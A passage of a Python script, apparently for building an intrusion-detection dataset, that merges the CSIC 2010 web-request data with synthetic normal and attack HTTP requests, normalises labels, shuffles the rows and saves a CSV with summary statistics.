    if "classification" in csic.columns:
        csic["classification"] = (
            csic["classification"].astype(str).str.strip().str.lower()
            .replace({
                "0": "normal", "1": "anomalous",
                "valid": "normal", "invalid": "anomalous",
                "benign": "normal", "malicious": "anomalous"
            })
        )

    # keep matching columns
    common_cols = [
        "method", "url", "host", "content_type",
        "content_length", "cookie", "accept",
        "content", "classification"
    ]
    for col in common_cols:
        if col not in csic.columns:
            csic[col] = ""
        if col not in synthetic_df.columns:
            synthetic_df[col] = ""

    csic_slim = csic[common_cols].copy()
    synthetic_slim = synthetic_df[common_cols].copy()

    hybrid = pd.concat([csic_slim, synthetic_slim], ignore_index=True)
    hybrid = hybrid.sample(frac=1, random_state=42).reset_index(drop=True)
    hybrid = hybrid.fillna("")

    print(f"\nMerged dataset summary:")
    print(f"  CSIC 2010 rows    : {len(csic_slim):,}")
    print(f"  Synthetic rows    : {len(synthetic_slim):,}")
    print(f"  Total rows        : {len(hybrid):,}")
    vc = hybrid["classification"].value_counts()
    for cls, cnt in vc.items():
        print(f"  {cls:12s}: {cnt:,} ({cnt/len(hybrid)*100:.1f}%)")
    return hybrid


def main():
    default_output = os.path.join(DATASET_DIR, "synthetic_dataset.csv")

    parser = argparse.ArgumentParser(description="Generate synthetic HTTP requests")
    parser.add_argument("--csic", default=None, help="Optional path to CSIC 2010 to merge immediately")
    parser.add_argument("--output", default=default_output, help=f"Output CSV path (default: {default_output})")
    parser.add_argument("--size", type=int, default=20_000, help="Total rows to generate")
    args = parser.parse_args()

    out_dir = os.path.dirname(args.output)
    if out_dir:
        os.makedirs(out_dir, exist_ok=True)

    n_normal = args.size // 2
    n_attack = args.size - n_normal

    # build synthetic dataset
    synthetic_df = generate_synthetic_dataset(n_normal, n_attack)

    if args.csic and os.path.exists(args.csic):
        final_df = merge_with_csic(args.csic, synthetic_df)
    else:
        if args.csic:
            print(f"CSIC file not found at '{args.csic}' - saving synthetic only.")
        final_df = synthetic_df

    # save file
    final_df.to_csv(args.output, index=False)
    print(f"Saved dataset to: {args.output}")
    print(f"File size: {os.path.getsize(args.output) / (1024 * 1024):.1f} MB")

    # quick preview
    print("\nDataset preview:")
    print(f"Shape: {final_df.shape}")
    print(f"Nulls: {final_df.isnull().sum().sum()}")
    print(f"Duplicates: {final_df.duplicated().sum():,}")

    return final_df


if __name__ == "__main__":
    main()